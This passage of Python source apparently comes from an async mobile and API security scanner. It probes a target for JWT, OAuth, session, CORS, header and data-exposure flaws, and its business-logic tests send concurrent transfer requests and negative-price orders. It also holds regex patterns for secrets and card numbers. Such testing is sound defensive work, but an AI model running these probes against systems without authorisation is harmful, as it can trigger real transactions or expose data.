            weak_algorithms = ['HS256', 'RS256']  # In some contexts
            if header.get('alg') in weak_algorithms:
                vulnerabilities.append({
                    'type': 'jwt_weak_algorithm',
                    'description': f'JWT uses potentially weak algorithm: {header.get("alg")}',
                    'severity': 'Medium'
                })
            
            # Check for sensitive data in payload
            sensitive_fields = ['password', 'secret', 'key', 'private']
            for field in sensitive_fields:
                if field in str(payload).lower():
                    vulnerabilities.append({
                        'type': 'jwt_sensitive_data',
                        'description': f'JWT contains sensitive data: {field}',
                        'severity': 'Medium'
                    })
            
            # Check expiration
            if 'exp' not in payload:
                vulnerabilities.append({
                    'type': 'jwt_no_expiration',
                    'description': 'JWT has no expiration time',
                    'severity': 'Medium'
                })
            
            # Add vulnerabilities to results
            for vuln in vulnerabilities:
                self.results['authentication_issues'].append({
                    **vuln,
                    'url': source_url,
                    'token': token[:50] + '...',  # Truncated token
                    'header': header,
                    'payload': payload
                })
                
        except Exception as e:
            self.logger.debug(f"Error analyzing JWT token: {e}")

    async def _test_oauth_vulnerabilities(self):
        """Test OAuth implementation vulnerabilities"""
        oauth_endpoints = [
            '/oauth/authorize',
            '/oauth/token',
            '/auth/oauth',
            '/.well-known/openid_configuration'
        ]
        
        for endpoint in oauth_endpoints:
            url = f"https://{self.target}{endpoint}"
            
            try:
                async with self.session.get(url) as response:
                    if response.status == 200:
                        content = await response.text()
                        
                        # Check for OAuth configuration issues
                        if 'client_secret' in content:
                            self.results['authentication_issues'].append({
                                'type': 'oauth_client_secret_exposure',
                                'url': url,
                                'description': 'OAuth client secret exposed',
                                'severity': 'High'
                            })
                        
                        # Check for insecure redirect URIs
                        if 'redirect_uri' in content and 'http://' in content:
                            self.results['authentication_issues'].append({
                                'type': 'oauth_insecure_redirect',
                                'url': url,
                                'description': 'OAuth allows insecure redirect URIs',
                                'severity': 'Medium'
                            })
                            
            except Exception as e:
                self.logger.debug(f"Error testing OAuth endpoint {url}: {e}")

    async def _test_session_management(self):
        """Test session management vulnerabilities"""
        # Test session fixation
        await self._test_session_fixation()
        
        # Test session hijacking
        await self._test_session_hijacking()

    async def _test_session_fixation(self):
        """Test session fixation vulnerabilities"""
        try:
            # Get initial session
            async with self.session.get(f"https://{self.target}") as response:
                initial_cookies = response.cookies
            
            # Try to login with existing session
            login_url = f"https://{self.target}/login"
            login_data = {'username': 'test', 'password': 'test'}
            
            async with self.session.post(login_url, data=login_data) as response:
                if response.status in [200, 302]:
                    final_cookies = response.cookies
                    
                    # Check if session ID changed after login
                    session_changed = False
                    for cookie_name in ['JSESSIONID', 'PHPSESSID', 'ASP.NET_SessionId', 'sessionid']:
                        if (cookie_name in initial_cookies and 
                            cookie_name in final_cookies and 
                            initial_cookies[cookie_name] != final_cookies[cookie_name]):
                            session_changed = True
                            break
                    
                    if not session_changed:
                        self.results['authentication_issues'].append({
                            'type': 'session_fixation',
                            'url': login_url,
                            'description': 'Session ID not regenerated after login',
                            'severity': 'Medium'
                        })
                        
        except Exception as e:
            self.logger.debug(f"Error testing session fixation: {e}")

    async def _test_session_hijacking(self):
        """Test session hijacking vulnerabilities"""
        try:
            async with self.session.get(f"https://{self.target}") as response:
                cookies = response.cookies
                
                # Check for secure and httponly flags
                for cookie in cookies.values():
                    if not cookie.get('secure'):
                        self.results['authentication_issues'].append({
                            'type': 'insecure_cookie',
                            'cookie_name': cookie.key,
                            'description': 'Cookie missing Secure flag',
                            'severity': 'Medium'
                        })
                    
                    if not cookie.get('httponly'):
                        self.results['authentication_issues'].append({
                            'type': 'cookie_accessible_via_javascript',
                            'cookie_name': cookie.key,
                            'description': 'Cookie missing HttpOnly flag',
                            'severity': 'Medium'
                        })
                        
        except Exception as e:
            self.logger.debug(f"Error testing session hijacking: {e}")

    async def test_data_exposure(self):
        """Test for data exposure vulnerabilities"""
        self.logger.info("Testing data exposure")
        
        # Test for sensitive data in responses
        await self._test_sensitive_data_exposure()
        
        # Test for information disclosure
        await self._test_information_disclosure()

    async def _test_sensitive_data_exposure(self):
        """Test for sensitive data exposure"""
        sensitive_endpoints = [
            '/api/users',
            '/api/user/profile',
            '/api/admin/users',
            '/api/config',
            '/api/settings',
            '/debug',
            '/status',
            '/health'
        ]
        
        for endpoint in sensitive_endpoints:
            url = f"https://{self.target}{endpoint}"
            
            try:
                async with self.session.get(url) as response:
                    if response.status == 200:
                        content = await response.text()
                        
                        if self._contains_sensitive_data(content):
                            self.results['data_exposure_issues'].append({
                                'type': 'sensitive_data_exposure',
                                'url': url,
                                'description': 'Sensitive data exposed in API response',
                                'severity': 'High'
                            })
                            
            except Exception as e:
                self.logger.debug(f"Error testing sensitive data exposure: {e}")

    async def _test_information_disclosure(self):
        """Test for information disclosure"""
        info_endpoints = [
            '/.env',
            '/config.json',
            '/package.json',
            '/composer.json',
            '/web.config',
            '/phpinfo.php',
            '/server-status',
            '/server-info'
        ]
        
        for endpoint in info_endpoints:
            url = f"https://{self.target}{endpoint}"
            
            try:
                async with self.session.get(url) as response:
                    if response.status == 200:
                        content = await response.text()
                        
                        if self._contains_configuration_data(content):
                            self.results['data_exposure_issues'].append({
                                'type': 'information_disclosure',
                                'url': url,
                                'description': 'Configuration information disclosed',
                                'severity': 'Medium'
                            })
                            
            except Exception as e:
                self.logger.debug(f"Error testing information disclosure: {e}")

    async def test_business_logic(self):
        """Test business logic vulnerabilities"""
        self.logger.info("Testing business logic")
        
        # Test race conditions
        await self._test_race_conditions()
        
        # Test price manipulation
        await self._test_price_manipulation()

    async def _test_race_conditions(self):
        """Test for race condition vulnerabilities"""
        # Test concurrent requests to sensitive endpoints
        race_endpoints = [
            '/api/transfer',
            '/api/purchase',
            '/api/withdraw',
            '/api/redeem'
        ]
        
        for endpoint in race_endpoints:
            url = f"https://{self.target}{endpoint}"
            
            # Send multiple concurrent requests
            tasks = []
            for i in range(5):
                task = self._send_race_condition_request(url, i)
                tasks.append(task)
            
            try:
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                # Analyze results for race condition indicators
                success_count = sum(1 for r in results if isinstance(r, dict) and r.get('success'))
                
                if success_count > 1:  # Multiple successful operations
                    self.results['business_logic_issues'].append({
                        'type': 'race_condition',
                        'url': url,
                        'successful_requests': success_count,
                        'description': 'Potential race condition vulnerability',
                        'severity': 'High'
                    })
                    
            except Exception as e:
                self.logger.debug(f"Error testing race conditions: {e}")

    async def _send_race_condition_request(self, url: str, request_id: int) -> Dict:
        """Send request for race condition testing"""
        try:
            data = {
                'amount': 100,
                'request_id': request_id
            }
            
            async with self.session.post(url, json=data) as response:
                if response.status == 200:
                    result = await response.json()
                    return {'success': True, 'data': result}
                else:
                    return {'success': False, 'status': response.status}
                    
        except Exception as e:
            return {'success': False, 'error': str(e)}

    async def _test_price_manipulation(self):
        """Test price manipulation vulnerabilities"""
        price_endpoints = [
            '/api/cart/add',
            '/api/order/create',
            '/api/purchase',
            '/api/checkout'
        ]
        
        for endpoint in price_endpoints:
            url = f"https://{self.target}{endpoint}"
            
            # Test negative prices
            test_data = [
                {'price': -100, 'quantity': 1},
                {'price': 0, 'quantity': 1},
                {'price': 0.01, 'quantity': 1000000},
                {'amount': -50},
                {'total': 0}
            ]
            
            for data in test_data:
                try:
                    async with self.session.post(url, json=data) as response:
                        if response.status == 200:
                            result = await response.json()
                            
                            # Check if manipulation was successful
                            if 'success' in result or 'order' in result:
                                self.results['business_logic_issues'].append({
                                    'type': 'price_manipulation',
                                    'url': url,
                                    'payload': data,
                                    'response': result,
                                    'description': 'Price manipulation vulnerability detected',
                                    'severity': 'High'
                                })
                                
                except Exception as e:
                    self.logger.debug(f"Error testing price manipulation: {e}")

    async def test_configurations(self):
        """Test configuration vulnerabilities"""
        self.logger.info("Testing configurations")
        
        # Test CORS configuration
        await self._test_cors_configuration()
        
        # Test security headers
        await self._test_security_headers()

    async def _test_cors_configuration(self):
        """Test CORS configuration"""
        try:
            headers = {
                'Origin': 'https://evil.com',
                'Access-Control-Request-Method': 'POST',
                'Access-Control-Request-Headers': 'Content-Type'
            }
            
            async with self.session.options(f"https://{self.target}/api", headers=headers) as response:
                cors_headers = response.headers
                
                # Check for overly permissive CORS
                if cors_headers.get('Access-Control-Allow-Origin') == '*':
                    self.results['configuration_issues'].append({
                        'type': 'permissive_cors',
                        'description': 'CORS allows all origins (*)',
                        'severity': 'Medium'
                    })
                
                if 'https://evil.com' in cors_headers.get('Access-Control-Allow-Origin', ''):
                    self.results['configuration_issues'].append({
                        'type': 'cors_origin_reflection',
                        'description': 'CORS reflects arbitrary origins',
                        'severity': 'High'
                    })
                    
        except Exception as e:
            self.logger.debug(f"Error testing CORS configuration: {e}")

    async def _test_security_headers(self):
        """Test security headers"""
        try:
            async with self.session.get(f"https://{self.target}") as response:
                headers = response.headers
                
                # Check for missing security headers
                security_headers = {
                    'X-Content-Type-Options': 'nosniff',
                    'X-Frame-Options': ['DENY', 'SAMEORIGIN'],
                    'X-XSS-Protection': '1; mode=block',
                    'Strict-Transport-Security': 'max-age=',
                    'Content-Security-Policy': 'default-src'
                }
                
                for header, expected in security_headers.items():
                    if header not in headers:
                        self.results['configuration_issues'].append({
                            'type': 'missing_security_header',
                            'header': header,
                            'description': f'Missing security header: {header}',
                            'severity': 'Medium'
                        })
                        
        except Exception as e:
            self.logger.debug(f"Error testing security headers: {e}")

    def _contains_sensitive_data(self, content: str) -> bool:
        """Check if content contains sensitive data"""
        sensitive_patterns = [
            r'password["\s]*[:=]["\s]*\w+',
            r'secret["\s]*[:=]["\s]*\w+',
            r'token["\s]*[:=]["\s]*\w+',
            r'api[_-]?key["\s]*[:=]["\s]*\w+',
            r'private[_-]?key',
            r'credit[_-]?card',
            r'ssn',
            r'social[_-]?security',
            r'\b\d{4}[- ]?\d{4}[- ]?\d{4}[- ]?\d{4}\b',  # Credit card pattern
            r'\b\d{3}-\d{2}-\d{4}\b'  # SSN pattern
        ]
        
        content_lower = content.lower()
        return any(re.search(pattern, content_lower) for pattern in sensitive_patterns)

    def _contains_user_data(self, content: str) -> bool:
        """Check if content contains user data"""
        user_data_patterns = [
            'email',
            'username',
            'user_id',
            'profile',
            'account',
            'personal'
        ]
        
        content_lower = content.lower()
        return any(pattern in content_lower for pattern in user_data_patterns)

    def _contains_mobile_vulnerabilities(self, content: str) -> bool:
        """Check if content contains mobile-specific vulnerabilities"""
        mobile_vuln_patterns = [
            'api_key',
            'hardcoded',
            'debug',
            'test_mode',
            'development'
        ]
        
        content_lower = content.lower()
        return any(pattern in content_lower for pattern in mobile_vuln_patterns)

    def _contains_configuration_data(self, content: str) -> bool:
        """Check if content contains configuration data"""
        config_patterns = [
            'database',
            'db_password',
            'connection_string',
            'server_name',
            'version',
            'environment'
        ]
        
        content_lower = content.lower()
        return any(pattern in content_lower for pattern in config_patterns)

    async def _analyze_api_response(self, url: str, method: str, response):
        """Analyze API response for vulnerabilities"""
        try:
            content = await response.text()
            headers = dict(response.headers)
            
            # Check for information disclosure in headers
            sensitive_headers = ['Server', 'X-Powered-By', 'X-AspNet-Version']
            for header in sensitive_headers:
                if header in headers:
                    self.results['data_exposure_issues'].append({
                        'type': 'information_disclosure_header',
                        'url': url,
                        'method': method,
                        'header': header,
                        'value': headers[header],
                        'description': f'Information disclosure in {header} header',
                        'severity': 'Low'
                    })
            
            # Check for error messages with sensitive information
            if response.status >= 400:
                if self._contains_sensitive_data(content):
                    self.results['data_exposure_issues'].append({
                        'type': 'sensitive_error_message',
                        'url': url,
                        'method': method,
                        'status': response.status,
                        'description': 'Error message contains sensitive information',
                        'severity': 'Medium'
                    })
                    
        except Exception as e:
            self.logger.debug(f"Error analyzing API response: {e}")

# Example usage
async def main():
    target = "api.example.com"
    
    async with MobileAPISecurityEngine(target) as engine:
        results = await engine.comprehensive_mobile_api_testing()
        
        print("Mobile and API Security Testing Results:")
        print(f"API Vulnerabilities: {len(results['api_vulnerabilities'])}")
        print(f"Mobile Vulnerabilities: {len(results['mobile_vulnerabilities'])}")
        print(f"GraphQL Vulnerabilities: {len(results['graphql_vulnerabilities'])}")
        print(f"WebSocket Vulnerabilities: {len(results['websocket_vulnerabilities'])}")
        print(f"Authentication Issues: {len(results['authentication_issues'])}")
        print(f"Authorization Issues: {len(results['authorization_issues'])}")
        print(f"Data Exposure Issues: {len(results['data_exposure_issues'])}")
        print(f"Business Logic Issues: {len(results['business_logic_issues'])}")
        print(f"Configuration Issues: {len(results['configuration_issues'])}")

if __name__ == "__main__":
    asyncio.run(main())